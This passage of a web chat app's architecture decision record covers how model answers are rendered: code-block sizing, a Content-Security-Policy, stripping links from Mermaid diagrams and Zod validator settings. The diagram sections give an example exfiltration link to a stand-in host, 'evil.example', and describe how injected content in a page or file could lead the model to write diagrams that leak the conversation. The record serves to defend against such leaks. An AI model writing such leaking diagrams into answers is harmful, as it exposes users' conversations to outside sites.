Streamdown draws each block of code with `content-visibility: auto` and `contain-intrinsic-size: auto 200px`, set on the element itself. A block that is off the screen is not laid out. It is a placeholder, 218 px high with its frame, until it has been near the window, and from then on it has its real height, which the browser remembers only for as long as that element lives.

Found on 2026-11-24 while a conversation was made to open where its reader left it ([ADR 0015](0015-the-web-chat-calls-the-api-from-the-browser.md), revision of that day), on production builds, in Playwright's builds of Chromium 158, Firefox 159 and WebKit 27.2:

- **The page jumped under a reader who went up through a stored conversation.** A conversation of 12 exchanges with 7 blocks of code above the window, each 352 px high, was gone up through with the wheel, 120 notches of 120 px, and a block of text in the middle of the window was watched across each notch. In WebKit it moved 254 px instead of 120 at 7 of them, once for each block of code that came into view: 134 px too far, which is the block's height less the placeholder's. In Firefox it moved 205 px at 6 notches. In Chromium it moved 120 px at every notch: Chromium keeps a reader's place itself when something above them changes its height, and hid it.
- **A place in a conversation could not be found again.** A reader who left a conversation 595 px into a message of 984 px came back to a message of 850 px, the code above them in it a placeholder again, and was 134 px from where they had been, in all three browsers. With the place measured from the block at the window's top instead, a place inside a block of code was still wrong in Chromium: at the first layout that block was a placeholder whose inside has no boxes, and a frame later it was 134 px higher.

#### Options considered

1. **Leave the placeholders, and have the page keep the reader's place where a browser doesn't.**
    - Con: the page hears of a block's new height after it was drawn, so it could only put the reader back a frame late, in every browser that doesn't do it itself. And a place inside a block of code can't be restored at the first layout by any reading of positions: the height isn't known then.
2. **A better guess at a block's height** (`contain-intrinsic-size`).
    - Con: a guess. A block of 5 lines and one of 60 have one placeholder.
3. **The real height from the first:** `content-visibility: visible`, by a rule of the page's own stylesheet over the library's.
    - Pro: nothing off the screen changes its height when it comes near the window, in any browser.
    - Con: blocks of code off the screen are laid out and painted with everything else. Measured below.

#### Decision

The third. **A rule in `app/globals.css` gives `[data-streamdown="code-block"]` `content-visibility: visible` and `contain-intrinsic-size: none`.** Both are `!important`: the library sets them in the element's own `style`, which only that overrides. An end-to-end test holds it (`e2e/code.spec.ts`): a block of code far above the window is as high before it has been in view as after. A second one opens a conversation again at a line inside a long block of code, and finds that line where it stood from the first frame. With the rule taken out, both fail: the heights differ by 674 px for the block of that test, and the line is 1,080 px off.

**Measured** on 2026-11-24, on the machine of this record's other measurements, the page as committed against the page with the rule, the two builds in turn, twice each:

| | Without the rule | With the rule |
|---|---|---|
| A block of code far above the window | 218 px, and 352 px once it has been in view | 352 px |
| 120 notches up through 12 exchanges: notches at which what the reader watched moved by something other than the notch, in WebKit, Firefox and Chromium | 7 (by 254 px), 6 (by 205 px) and 0 | 0, 0 and 0 |
| A conversation of 100 exchanges opened from the list: the longest frame, the middle of four, in Chromium, WebKit and Firefox | 16.8 ms, 33 to 34 ms, 41.7 to 41.9 ms | 16.8 ms, 37 to 39 ms, 41.7 ms |
| The same: until all of it is shown | 216 to 333 ms, 275 to 480 ms, 292 to 542 ms | 200 to 317 ms, 294 to 466 ms, 267 to 525 ms |
| 300 exchanges, until all of it is shown, in Chromium and WebKit | 634 to 750 ms, 1,119 to 1,217 ms | 817 to 883 ms, 1,193 to 1,265 ms |
| 300 exchanges opened by their address, Chromium at a quarter of the CPU's speed | 3.2 to 3.3 s | 3.8 to 4.1 s |
| A stored conversation with code in eight languages: the longest frame, in Chromium, WebKit and Firefox | 33 ms, 51 to 94 ms, 42 to 67 ms | 17 to 33 ms, 46 to 95 ms, 50 to 75 ms |

No frame got longer. A long conversation takes longer to be whole on the page, behind its first screen, which is drawn at once either way: a fifth longer for 300 exchanges in Chromium.

#### Consequences

- **A reader who goes up through code is no longer moved by it,** in any of the three browsers.
- **A place inside code, or under it, opens where it was left** (ADR 0015, revision "a conversation opens where its reader left it").
- **An upgrade of Streamdown is checked against the rule too:** the end-to-end test fails if the library sizes a block of code late in some other way.
- **What else the library sizes late was not looked for.** A diagram is drawn after the page that holds it, and its height is not known before. A place is measured from the block at the window's top for that reason, and not from its message's top.

#### Why now, and not at the start

Chromium hid it. The performance runs time the frames of a long conversation in all three browsers, and ask in Firefox and WebKit whether a reader's wheel is kept while older messages come in, not whether the page moves by more than the wheel when a block of code comes into view. It showed when a reader's place had to be found again to the pixel.

### 2026-12-09: what the rule costs a window resized, or light and dark changed

The revision above measured what the rule costs a conversation's opening, and no frame got longer. It didn't measure a window made narrower or wider, or light and dark changed, where the rule does cost. **Measured** at the performance run of 2026-12-09, on `0c52cc4`, in Chromium 158, Firefox 159 and WebKit 27.2, under a conversation of 600 messages with 200 blocks of code in it: the window to 1,000 px wide and back to 1,440, and the system's setting to dark and back to light, each change four times as the page is, four times with the rule taken out by the probe, and four times with the rule put back. The longest frame, with the rule, in its eight tries:

| | To 1,000 px wide | Back to 1,440 | The system goes dark | Back to light |
|---|---|---|---|---|
| Chromium | 133 to 167 ms | 133 to 167 ms | 167 to 200 ms | 150 to 183 ms |
| WebKit | 78 to 104 ms | 87 to 107 ms | 268 to 296 ms | 265 to 302 ms |
| Firefox | 91.6 to 92.5 ms | 91.6 to 103.3 ms | 108.5 to 141.7 ms | 116.7 to 133.5 ms |

Without the rule: Chromium 83 to 117 ms for each of the four; WebKit 69 to 76 and 48 to 72 ms for the width, and 249 to 265 ms for the system's setting; Firefox 83 to 92 and 83 to 100 ms, and 100 to 133 ms. **So the rule costs Chromium some 50 to 80 ms of each of the four, WebKit some 20 to 40 ms of each, and Firefox next to nothing.** It stays: without it the page jumps under a reader who goes up through code, and a place inside code can't be found again (the revision above), where this is one frame of a change a reader makes now and then. Since this run, [the performance page](../performance.md) holds a number for that frame: no more than 350 ms, in all three engines, at the machine's own speed.

### 2026-12-09: what else the library sizes late: a diagram, and nothing else that was tried

The revision "a block of code has its real height from the first" says under its "Consequences": "What else the library sizes late was not looked for. A diagram is drawn after the page that holds it, and its height is not known before." **Looked for** at the performance run of 2026-12-01, on a production build of `64b6538` with the fake model, in Playwright's builds of Chromium 158, Firefox 159 and WebKit 27.2, by scripts outside the repository: one answer with every kind of block the library draws, a heading, a paragraph with maths inside it, three lists, a quote, a table, a formula, a block of code, two diagrams, two images, a rule, a footnote and raw HTML, 19 blocks as drawn, 16 windows above the window's top in a conversation of 28 messages opened by its address. Each block's height was read before it had ever been in view, 4 s later, brought to the window's middle one by one, and back out of view.

- **17 of the 19 blocks have their height from the first layout,** within a pixel at each of those readings. No element of the answer has a `content-visibility` other than `visible`. An image is not drawn at all: the page shows "[Image blocked: …]", a line of text.
- **A diagram has three heights:** 96 px when the conversation is first laid out; 292 px a moment later, when the library's code for diagrams is in, wherever the diagram is, so that in Chromium the answer got 392 px higher 0.27 s after it was whole, never in view, and a reader at the end stays at the end; and its own height only once it has been in view, when it is drawn, 420 px and 369 to 375 px here.
- **What a reader sees who comes up to a diagram with the wheel,** the block under the diagrams watched at every frame, and the scroller's place beside it: as the diagram comes into the window its block shrinks from 292 to 144 px, and 33 ms later in Chromium, 67 ms in Firefox and 128 ms in WebKit takes its own height. The text under it jumps up by 148 px and down again by 225 to 276 px, in the three engines. The scroller doesn't move, so nothing puts the reader back.

**Still so:** nothing puts the reader back, and nothing was changed for it; the limit stays as the revision "a block of code has its real height from the first" left it, with its figures now. **Still not measured:** "nothing else" is nothing else of the 19 blocks tried, in one answer: the same kinds of block in other answers, with other content, were not tried.

### 2026-12-12: a passage's number is a button the page makes

#### Context

An answer whose model was shown passages of documents names those it used by their numbers, `[3]`, `【3】` or `[2, 5]`, and the page lists the passages under the answer, each of which opens to its text ([ADR 0062](0062-the-page-shows-the-files-a-question-brought-and-the-passages-its-answers-model-was-shown.md); [ADR 0063](0063-a-passages-text-is-read-from-the-api-when-its-item-is-opened.md)). [ADR 0064](0064-a-passages-number-in-an-answer-leads-to-its-passage.md) makes each such number a button that leads to its passage. A button in an answer's words is an element the rules above never let a model make: the library's cleaning has no `button` in its schema, and keeps no `role` and no `data-` attribute of a `span`, and loosening it is what this record rules out.

#### Decision

**What an answer may do is unchanged.** HTML in it is never obeyed, and the cleaning's schema is as it was: a `<button>`, or a `<span role="button">`, that a model writes is shown as text, with or without passages. The one new element is made by the page itself, after the cleaning and before `harden`, from digits alone:

- `components/chat/markdown.tsx` gives the library, for an answer whose turn's model was shown passages, the cleaning, a plugin of the page's own (`passageNumbers` in `lib/chat/markdown.ts`), then `harden`, the cleaning and `harden` the very ones of `SAFE`; for any other answer, and for a thought, `SAFE` itself, the same object as before;
- the plugin reads the parsed answer, never its text, and never inside a link, code or a formula, as the rules of "Read as models write" above, and makes `<span role="button" tabindex="0" data-passage="3" aria-label="Passage 3">` of a number the turn's record has, never a `button` element, which is laid out as one piece and broke lines around it otherwise than around the plain text, its words the model's own, so that the answer's text is the model's words, character for character; nothing of the model's is in an attribute but those digits, and the page hears Enter and Space on it itself;
- `harden` runs after it, as it ran after the cleaning, and keeps the last word on every link and picture.

The rest, which numbers, when, what a press does, and what the line under the answer says, is ADR 0064's.

#### Consequences

- **A rule of this record has a second list:** what an answer may do is decided in one file still, and a test fails for the list with numbers as for `SAFE`, under a turn shown passages: HTML is text, a picture is not fetched, also at a `blob:` address, which the cleaning alone stops, a link opens only after its address was shown, and a link to `javascript:` or to a `blob:` address is no link (`components/chat/markdown.test.tsx`).
- **An answer's words hold an element of the page's own:** the article is still the model's words, but no longer the library's elements alone.

#### Why now, and not at the start

At the start, nothing an answer said led anywhere on the page, and the cleaning had nothing of the page's to leave alone. The passages an answer names, and the line under it that lists them, came with ADR 0062, and a number that leads to one with ADR 0064.

### 2026-12-24: a page asks no other site for anything

What no longer holds: under "What an answer can't do", that a diagram has no HTML in its labels, and "no clicks" but for a script that a click would run: a node can be a link (below, "What is left"); and under "Not done yet", "no Content-Security-Policy".

A diagram's source is read by Mermaid, and `harden` never sees the addresses in it. In Chromium, with Mermaid 11.17.2, each of these had the browser ask another site as the diagram was drawn, with no click: a picture as a node's shape; an `<img>` in a label, which the strict mode leaves in; an address in a state diagram's `classDef`; and one in the `fontFamily` or the `themeCSS` of the settings a diagram may bring. A web page or a file that had the model write such a diagram could so be sent what was said.

**Decided:**

- **The web app's server sends everything with a Content-Security-Policy that names no other origin** (`policy` in `apps/web/next.config.ts`). By itself it stopped every one of these. Its looser words are each there for something that fails without it: inline scripts, Next.js's own among them; WebAssembly, for the worker that colours code; inline styles, which a diagram's drawing brings; a picture at a `data:` address, for a diagram's download as a PNG; and under `next dev` alone `'unsafe-eval'`, for React. No nonces: they would have every page rendered anew at each request. So the policy is no lock against a script in the page; that no HTML is obeyed still is.
- **And no site may show one of the app's pages in a frame** (`frame-ancestors 'none'`), which `default-src` doesn't stand for, as it doesn't for `base-uri` and `form-action`. No page of the app shows another in a frame, so the app's own site is refused as any other is.
- **Mermaid is told two things more** (`DRAWN_ONLY` in `components/chat/markdown.tsx`): a label's HTML loses every attribute but the ones a formula is written with, none of which holds an address, and a diagram can't change the settings that are written into its styles. A second lock, and not a whole one: Mermaid has no setting against a picture as a node's shape, or an address in a `classDef`.

**Considered:** Mermaid's HTML labels off, which stops an `<img>` in a label too. But Mermaid then drew the words of a mindmap's round node half outside of it, and `#quot;` as `&quot;`. With the attributes gone, ordinary diagrams of nine kinds were drawn as before, to the byte, but that words that a label's HTML coloured lose that colour. A formula needs its own: without them "n choose k" was drawn as the fraction n/k.

**What it costs:** a diagram with a picture as a node is shown as it was written, and one that brings a font, CSS or a theme's colours of its own is drawn without them.

**In three browsers** (2026-12-25, Playwright's Chromium, Firefox and WebKit, on the built page and under `next dev`): a heading, formulas, a table, coloured code and a diagram were drawn, in light and in dark and after a reload, every page came with the policy, a page that doesn't exist and a script's file among them, and hot reload connected. One thing was refused, on every page: the chat library's validator (Zod, in the AI SDK) tries `Function("")` once, to learn whether it may make code of its own. It takes the refusal for its answer, and validates each piece of an answer's stream the slower way. An answer of 1,500 words took the page the same script time with the policy and with its header taken off, 0.183 s and 0.185 s, the median of four each in Chromium. Firefox writes an error into its console for it; the other two write nothing.

**What is left:**

- the policy stops what a page loads, not where a link leads. A diagram can make a node a link (`click A href "…"`), which Mermaid's strict mode draws as one. A click on it did nothing in the three browsers, but the middle button had the browser ask for its address, and so did Enter on the node once it has the keyboard, neither asking first, as a link in an answer's words does. Not mended here;
- Firefox's line of error at each page, above.

### 2026-12-26: a diagram's drawing holds no link

What no longer holds: in the revision before this one, that a node can be a link, and with it the first item of its "What is left". "No clicks", under "What an answer can't do", holds again for links.

A diagram can make a node a link, and Mermaid 11.17.2 draws it as one in its strict mode too: an `a` around the node, with the address the model wrote. Seen on 2026-12-25 in Chromium, Firefox and WebKit, with `click A href "https://evil.example/?said=everything"`: a plain click did nothing, the middle button had the browser ask for the address in a new tab, and so did Enter once the node had the keyboard, where Chromium's tab left the chat for it. Nothing asked first or showed the address, as the dialog does for a link in an answer's words. So a web page or a file that had the model write such a diagram could be sent what was said, at one press. The policy of the revision before this one stops what a page loads, and not where a link leads.

**Decided:**

- **No `a` is left in a drawing.** The page's own wrapper around Mermaid (`diagrams` in `components/chat/markdown.tsx`) hands the library a drawing whose every `a`, SVG's or HTML's, was replaced by an element that is no link, a `g` or a `span`, with what the `a` held in it (`withoutLinks` in `lib/chat/drawings.ts`). The library asks that wrapper both for the drawing on the page and for the one it downloads, so neither holds a link.
- **Of the `a`'s attributes the new element keeps `transform` alone.** The `a` around a node is the element Mermaid puts in the node's place (`insertNode` and `positionNode`, `chunk-GVQU2GXP.mjs:30` to `:93`): without its `transform` the node would stand in the drawing's corner. A place can hold no address. The rest goes: the address, the `title`, the class that draws a kanban ticket's words as a link, and `data-look`, which no rule of Mermaid's styles reads there: each asks for a class on the same element, and this `a` has none of those.
- **A drawing with no `a`, `noscript` or `template` in it is handed on as the very text Mermaid returned.**
- **The drawing is read by the HTML parser and changed as elements,** never by a pattern over its text, nor by an XML parser, which may refuse what HTML writes of an SVG. It is read in the body of a document that `DOMParser` made, where nothing runs and nothing is fetched, and the new elements are that document's as well: in a probe, a picture inside a link that was moved into an element of the page's own was asked for, an HTML picture by WebKit and an SVG one by Firefox, and neither by Chromium.
- **It is read as the page reads it,** since wherever the two readings differ, some markup is a link on the page alone. Three differences were found, each with a text made for it, in a probe in the three browsers on a page with a doctype:

    - the document has a doctype, as the page has. One that `DOMParser` makes of no text is read by the older rules in Chromium and Firefox, where its `compatMode` says `BackCompat`: by them a table doesn't end a paragraph, and a text made of that left the page a link in both. WebKit's said `CSS1Compat` with a doctype and without, and left none;
    - it is no `template`'s. WebKit reads a form inside a form there, which it drops on the page, and a text made of that left the page a link in WebKit alone;
    - a `noscript` is taken out, with what it holds. The page runs scripts and that document doesn't, so what a `noscript` holds is text on the page and elements there: a link written inside an attribute's value was a link on the page alone, in Chromium and WebKit; Firefox read it alike in both. A `template` is taken out too: what it holds is not among its children, so a `noscript` inside one isn't found, and such a text left the page a link in the same two. The page shows nothing of either, so nothing drawn is lost.

- **What was written anew is read again** until none of the three is found, since some markup reads otherwise the second time: in the same probe, a style's text became a link in each of the three browsers. With all of these, none of the probe's ten texts left the page a link in any of the three. Mermaid, which cleans what it returns, wasn't seen to write any such markup.
- **`bindFunctions` is not handed on.** A gantt chart's link is no `a` but a function, whatever the security level: `window.open` of the address in the page's own tab (`ganttDiagram-EL5Y4UJY.mjs:1291` to `:1306`), which Mermaid returns for the page to bind to the drawing's clicks. Streamdown 2.7.1 names that function in none of its files, so a click on such a task did nothing; a later version that called it would have had a plain click lead away. What else Mermaid returns is handed on as it is.

**Considered:**

- **The addresses taken from the `a`s, which stay.** "No `a` in a drawing" is one thing to hold and to test, and an `a` that stays can be given an address again, as by an animation of its `href`.
- **The dialog, as for a link in an answer's words.** It is the library's, for the links it draws itself. A drawing is markup it sets as it is, and a browser follows a link in more ways than a click: the middle button, the keyboard, its own menu, a drag.
- **A rule of the styles, or handlers on the page.** They stop the pointer, not the keyboard or the browser's menu.
- **A setting of Mermaid's.** None keeps a node's link from being drawn: `insertNode` asks only whether the node has one. The level `sandbox` draws into a frame, links included, from a `data:` address, and lets that frame open tabs and lead the page away on a press (`mermaid.core.mjs:1070` and `:1232` to `:1238`).

**Which diagrams drew a link,** in a probe in Chromium that told Mermaid what the page tells it, each written with an address of another site. The files named in this revision are in the package's `dist/chunks/mermaid.core/`, but for `mermaid.core.mjs`, in `dist/`:

| Diagram | Written as | What Mermaid drew |
|---|---|---|
| Flowchart, and `swimlane-beta` | `click A href "…"`, `click A "…"` | an `a` around the node (`chunk-GVQU2GXP.mjs:51`) |
| Class diagram | `click A href "…"`, `link A "…"` | the same (`chunk-GVQU2GXP.mjs:51`) |
| State diagram | `click A href "…"`, `click A "…"` | an `a` around the state (`chunk-IMKFNOWR.mjs:1049` to `:1062`) |
| Sequence diagram | `link A: words @ …`, `links A: {…}` | an `a` for each, in a menu under the actor (`sequenceDiagram-WJ2MYXX4.mjs:1953`). The menu is in sight only with the setting `forceMenus`, which a diagram can bring: the click that would open it is taken out by Mermaid's own cleaning |
| Kanban board | a ticket, with the setting `ticketBaseUrl`, which a diagram can bring | an `a` around the ticket's number (`chunk-4HAMMTFA.mjs:5441`) |
| Gantt chart | `click a href "…"` | no `a`: the function above. The `a` of `ganttDiagram-EL5Y4UJY.mjs:1781` is written at the level `sandbox` alone |
| A label drawn as HTML: a flowchart's, a class or state diagram's, an entity relationship diagram's, a mindmap's, a block or requirement diagram's, an architecture's, an event model's | `<a href="…">` | an `a` with no address, which what Mermaid is told takes away (`DRAWN_ONLY`): no link, and replaced all the same |

C4's `$link` drew no `a`. Neither did an `<a href="…">` in the words of a pie chart, a journey, a timeline, a quadrant chart, a git graph, a Sankey diagram, an XY chart, a packet, a treemap, a radar chart, a Venn diagram, an Ishikawa diagram, a tree view, a railroad diagram and a Cynefin framework. Nor did anything else that was drawn hold an address that a press follows: a formula's `\href`, an `href` on an element of MathML, and the addresses of a form and of a map's area were each gone from the label. And a diagram's own settings didn't change what Mermaid is told of labels (`dompurifyConfig`), written either way a diagram can bring settings. A Wardley map and the diagram `info` were not tried: read, the code of neither writes an `a`, a `foreignObject` or a label's HTML (`wardleyDiagram-VM6X3IG4.mjs`, `infoDiagram-27XIBGKW.mjs`).

**Held by** `lib/chat/drawings.test.ts`, each kind of `a` by itself, a `noscript`, alone and in a `template`, and the second reading, with the probe's texts for those; `components/chat/markdown.test.tsx`, that the page's drawing went through it and that the library is given no `bindFunctions`; and `e2e/answers.spec.ts`, a diagram of each row above on the page. What a browser makes of the other ways to read a drawing, the simulated page of the component tests can't show: it fetches nothing, and reads a piece of markup by the newer rules whatever its document's, so the table's text is in no test. For the doctype and for whose the new elements are, `lib/chat/drawings.test.ts` holds the choice itself: the mode of the documents the drawing was read in, and that the page's own document made no element. A `template` of the page's document in the function's place fails those; one that the read document made fails no test, and the function's comment alone speaks against it.

**What it costs:**

- **A diagram's links are gone without a word.** Nothing on the page says that a node was one. The diagram's source, which the library's buttons copy and download, still has the address.
- **A flowchart's or a class diagram's node, and a gantt chart's task, still have the pointer's hand over them,** as a link has: Mermaid gives what was made a link the class `clickable`, whose cursor its styles set (`chunk-SHT3W25Y.mjs:2458`, `chunk-TICWLB2K.mjs:1986`, `ganttDiagram-EL5Y4UJY.mjs:2136`), and that class is on the node itself. A press on it does nothing.
- **Each drawing is read once more than it was, and one with a link twice.** For a flowchart of 200 nodes, 326 kB of markup, that took 2.4 ms in Chromium, 3 ms in Firefox and 4 ms in WebKit, and with a link on one node 5.2, 6 and 10 ms: the median of 40 on an empty page, on the development machine, the longest of any 13.5 ms. To draw a flowchart of 200 nodes took Mermaid 474 ms, in Chromium.

**In three browsers** (2026-12-26, Playwright's Chromium 158, Firefox 159 and WebKit 27.2, on the built page):

- **The end-to-end test, in Chromium.** On the code before this change, the middle button opened a tab at the address from seven of its nine diagrams, all but the gantt chart and the label. With it, none of the nine has an `a`, or the address anywhere in its drawing; nothing in them takes the keyboard; neither button opens a tab or asks anything of another site, where the same press on a link of the page's own does open one; and each linked node stands where it stands in the same diagram without the link.
- **A probe in the three, with nine diagrams of its own in one answer,** two flowcharts, two class diagrams, a state diagram, a gantt chart, a sequence diagram without `forceMenus`, a kanban board, and a flowchart without a link, every request to the address refused and counted. Before the change, each of the six with a node or a ticket made a link had an `a` with the address in its drawing. The middle button on it had the browser ask for the address, in a new tab in Chromium and Firefox and in the page's own in WebKit; Enter with the keyboard on it asked too, and Chromium's tab left the chat. Tab from the box put the keyboard into a drawing in Chromium, four times in eighty presses. The sequence diagram's `a` was in its drawing, out of sight. Firefox drew the kanban board and the sequence diagram only in the run after the change: the probe's own middle button on the gantt chart, which is no link, had started Firefox's scrolling mode. With the change, in each of the three: no drawing of the nine has an `a` or the address in it, nothing in one takes the keyboard, by Tab or put there, and the middle button on what was a link asks nothing and opens no tab.

**What is left:**

- a label's HTML keeps its tags, a form with a button or a box among them. In the three browsers, on the page before this change, the pointer's press on such a button did nothing, as on a link; Enter with the keyboard on the button, or in the form's box, had the browser load the page again, at its own address: the form's `action` is taken away, and the policy lets a form go to this site alone. A button without a form, and a folded line, did nothing to the page. Not mended here;
- while Mermaid draws, it keeps the drawing at the end of the page itself, link and all, and takes it away when it is done (`mermaid.core.mjs:1308` to `:1310`, `:1373`). Read, and not seen.

**Why only now:** the first form of this record took "strict mode" to mean that a diagram has no clicks, and its tests drew no diagram with a link. The review of 2026-12-25 looked for what the policy, new then, doesn't stop, and found it.

### 2026-12-27: the chat library's validator is told not to try to compile

What no longer holds: in the revision "a page asks no other site for anything", that one thing was refused on every page, with the validator's try and Firefox's error that it tells of, and the second item of its "What is left", that error again; and its sentence that the validator, refused, "validates each piece of an answer's stream the slower way". The library asks Zod through `safeParseAsync`, and Zod takes a compiled parser for a synchronous parse alone (`ctx.async === false`, `v4/core/schemas.js`): each piece was validated the same way before the policy and under it, and is now. That is why an answer took the same script time there with the policy and without, and what was measured of it still holds.

The chat library validates with Zod, which compiles a parser of its own for an object's shape where a page may make code of text. Whether it may, it learns by one try, `new Function("")`, made when the first such shape is (`v4/core/schemas.js` and `v4/core/util.js` of Zod 4.6.7), which is while the library's own modules are evaluated. So at every page's load the policy refused it once, the browser reported the refusal, and Zod took it for its answer. Nothing was wrong on the page, but the try wasn't free: on a first visit some 40 ms of script with the CPU slowed four times.

**Decided:**

- **The validator is told not to try,** by Zod's own setting for it, `config({ jitless: true })`, in a module that does nothing else (`lib/chat/validator.ts`). Told so, Zod never asks whether it may, and nothing is refused.
- **Every module that imports `ai` or `@ai-sdk/react` at run time imports that one first,** before anything else: `components/chat/chat.tsx` and `lib/chat/turns.ts` today. The try comes with the library's own evaluation, so a setting made after that is made too late.
- **`zod` is the web app's own dependency, pinned,** at 4.6.7. `ai` names no version of it: it asks to be given one of a range (`^3.25.76 || ^4.1.8`), and was given 4.6.7 before too, without the app naming it. Named, the app's copy is the one `ai` is given, so the setting reaches the copy that validates. The app imports it as the library does, from `zod/v4`.

**Held by** `e2e/policy.spec.ts`, which opens a new conversation, a stored one, the login and the inbox in a real browser and has nothing refused at any of them, where the page before this change had an `eval` refused at the first; and `lib/chat/validator.test.ts`, that the setting is on, and that whatever imports the library imports the module first, read from the app's own files.

**Considered:**

- **The setting written by the page's first inline script** (`lib/frame.ts`), under the global name Zod keeps it by. It needs no order of imports. But `__zod_globalConfig` is a name Zod doesn't publish, where `config` is its own way, and it is one more thing in the script that every page begins with.
- **`'unsafe-eval'` in the policy.** Never: it would let any script on the page make code of text.
- **Leaving it,** at some 40 ms of a phone's first visit, and a line of error in Firefox's console at every page.

**What it costs:** one more pinned dependency, to hold against the range `ai` asks for when either is upgraded. Nothing changes in how anything is validated, on the built page, under `next dev` or in the component tests: only the try is gone.

**Why only now:** the revision of 2026-12-24 measured an answer as it arrives, 0.183 s of script with the policy and 0.185 s with its header taken off, and found no cost. The phase's performance run of 2026-12-26 was the first to measure a first visit under the policy, with its header taken off beside it, and found the cost at the load.

**Measured** on 2026-12-26, in Chromium, before anything was built:

- **With the policy and with its header taken off,** twelve visits each, in turns, in four runs, the CPU at a quarter of its speed and the connection not slowed: the box could be typed into after 453 to 468 ms and after 412 to 425, with 278 to 285 ms of script and 235 to 242.
- **On the phone profile,** the CPU at a quarter and slow 4G, in the middle of ten visits: after 2,059 to 2,071 ms as the page was, and after 1,990 to 2,009 on the build of `v0.4.0`, which has no policy. [The performance page](../performance.md) holds 2.0 s.
- **There too, with the validator told not to try,** by a script before the page's own and no new build: after 2,027 to 2,028 ms, the policy kept and nothing refused. So this is a part of what the first visit has become slower by, and not all of it.

**On the build as committed,** on 2026-12-27, on the phone profile, ten visits a leg and three turns, two builds in turns on one stack:

- **beside the build before it** (`954f8fb`): the box after 2,038 to 2,059 ms in the middle of ten before, and after 2,001 to 2,013 now; the largest paint after 2,048 to 2,072 ms and after 2,016 to 2,028. Nothing is refused where one `eval` was, with 181 bytes more of script before the largest paint. `e2e/policy.spec.ts`, run against that stack, failed on the build before and passed on this one;
- **beside the build of `v0.4.0`:** the box after 1,975 to 1,999 ms there and after 2,009 to 2,021 now. What is left is the page's scripts: 268,591 bytes before the largest paint where 264,821, the last of them in after 1,694 to 1,701 ms where 1,661 to 1,670;
- **in Playwright's Chromium, Firefox and WebKit,** a new visitor at `/`, `/login` and `/inbox`: nothing refused and nothing in a console, where the build before had one `eval` refused at each page in all three, and Firefox's console its line of error.

**Mistakes planted,** in a scratch copy, never the tree: four (the setting off; in `lib/chat/turns.ts`, the library imported before the module; in `components/chat/chat.tsx`, the module not imported, and imported second), each caught by `lib/chat/validator.test.ts`.

### 2026-12-27: one diagram is told and drawn at a time

What no longer holds: nothing above. This is a fault of the page's own that the revisions above didn't see, since no test before 2026-12-26 drew a swimlane.

A diagram that Mermaid can draw was now and then shown as written, "This diagram can't be drawn as it was written.", and stayed so: a swimlane (`swimlane-beta`) with another diagram near it in the same answer. The end-to-end test of the revision "a diagram's drawing holds no link" found it, which draws a swimlane and its twin among fifteen diagrams: on 2026-12-27 it failed on a runner, in the third run it ever had there, at a push that changed documents alone.

**Why.** Mermaid 11.17.2 keeps one configuration for the whole page. Its `initialize` makes that anew from what it is told, and the page's wrapper (`diagrams` in `components/chat/markdown.tsx`) called it before every drawing, to say the theme and what `DRAWN_ONLY` holds. A swimlane keeps the name of its layout in the same configuration for as long as it is drawn (`setConfig({ layout })`, `chunk-6HLVECFW.mjs:2591`), and the function that draws an edge asks the configuration for that name (`insertEdge`, `chunk-YD6RSKXN.mjs:761` and `:773`). Mermaid draws one diagram at a time, by a queue of its own; the call that tells it waited in no queue. So when a second diagram came into view while a swimlane was being drawn, and the first swimlane of a page fetches its layout's code in the middle of that, the name was gone: the edge of two points that the swimlane's layout had made was cut as another layout's edges are, and Mermaid threw `Cannot read properties of undefined (reading 'x')`. The chat library shows a drawing that failed as written, and doesn't try it again.

**Decided:** the wrapper has a diagram told and drawn only once the one before it was drawn, or failed: one chain for the page, both themes in it (`before` in `components/chat/markdown.tsx`). Since Mermaid draws one at a time already, no diagram is on the page later for it.

**Considered:**

- **Telling Mermaid once, at the first drawing,** as the library's own plugin does where it is given no settings. The theme changes with the page's scheme, so it would be told again then, in the middle of whatever is being drawn at that moment.
- **Telling it only when the theme changed.** The same call in the middle of a drawing, more rarely: a fault that is seen less often is found later.
- **Drawing a failed diagram once more.** It would hide this fault and any other of the kind, and draw twice every diagram a model wrote wrongly, which is the usual reason one fails.
- **Saying the settings in the diagram's own source,** as a directive, which Mermaid keeps for as long as that diagram is drawn. A directive can't say the settings that `secure` names, by Mermaid's own rule, and the page would write into a model's text.

**Measured** on 2026-12-27, on the development machine, against the end-to-end stack with its fake model, in Playwright's Chromium 158:

| | Before | After |
|---|---|---|
| The test "a diagram holds no link, whatever kind it is", 40 times, five at once | 4 failed, each at the swimlane or its twin | 0 of 80, in two such runs |
| The test's question asked by a probe, four pages at once, 14 times each | of 54 that were read, 3 had one of the two swimlanes shown as written | all fifteen diagrams drawn in 56 of 56 |

In each of the probe's three, the error above was thrown from `intersectRect`, under `insertEdge`: read through the browser's debugger, since the page shows nothing of it. Two of the first 56 tries read the page before its answer had a block, the probe's own fault. On a runner the test had passed twice before it failed.

**Tests:** two in `components/chat/markdown.test.tsx`. With two diagrams in view, the second is told to Mermaid only once the first was drawn; and a diagram that can't be drawn doesn't keep the next one from being drawn. Without the chain the first fails; with a failed drawing kept in it, both do. What Mermaid itself makes of two diagrams in view together only a real browser shows, and there the fault came in one run of ten: the end-to-end test above stays the one that draws a swimlane beside other diagrams.

**What is left:**

- **A drawing that never ends would hold up every diagram after it,** on that page, until it is loaded again. Mermaid's own queue has the same end, and none was seen.
- **Whatever else a diagram keeps in Mermaid's configuration while it is drawn is safe only while this holds.** In 11.17.2 that is the swimlane's layout, and two settings that are the same as what `initialize` gives (`flowchart.arrowMarkerAbsolute`, `sequence.wrap`). An upgrade of Mermaid doesn't change that the page tells it one diagram at a time.

### 2027-01-01: what the page writes on a block of code, a table and a formula

What the page itself adds to what a model's words are drawn as was a passage's number, a button (revision "a passage's number is a button the page makes"), and the name of a task list's box ([ADR 0103](0103-an-accessibility-checker-walks-the-pages-places-in-the-end-to-end-tests.md)). There are two things more, the attributes by which what scrolls sideways by itself takes the keyboard (ADR 0103, revision "what scrolls sideways by itself in an answer takes the keyboard"):

- **on a block of code and on a table,** `tabindex`, and on the block a group's role and the name "Code" too, written by a plugin of the page's own (`keyboardStops` in `lib/chat/markdown.ts`) between the library's cleaning, which would take them away, and `harden`;
- **on a formula that stands alone,** but for one in a link's words, the same with the name "Formula", and these **after `harden`**: the library draws formulas by a plugin that it runs after all it is given, so the page runs that plugin inside one of its own (`withFormulaStops` in `components/chat/markdown.tsx`). What is written there is on elements that KaTeX made, and `harden` has had its word by then on everything a model wrote.

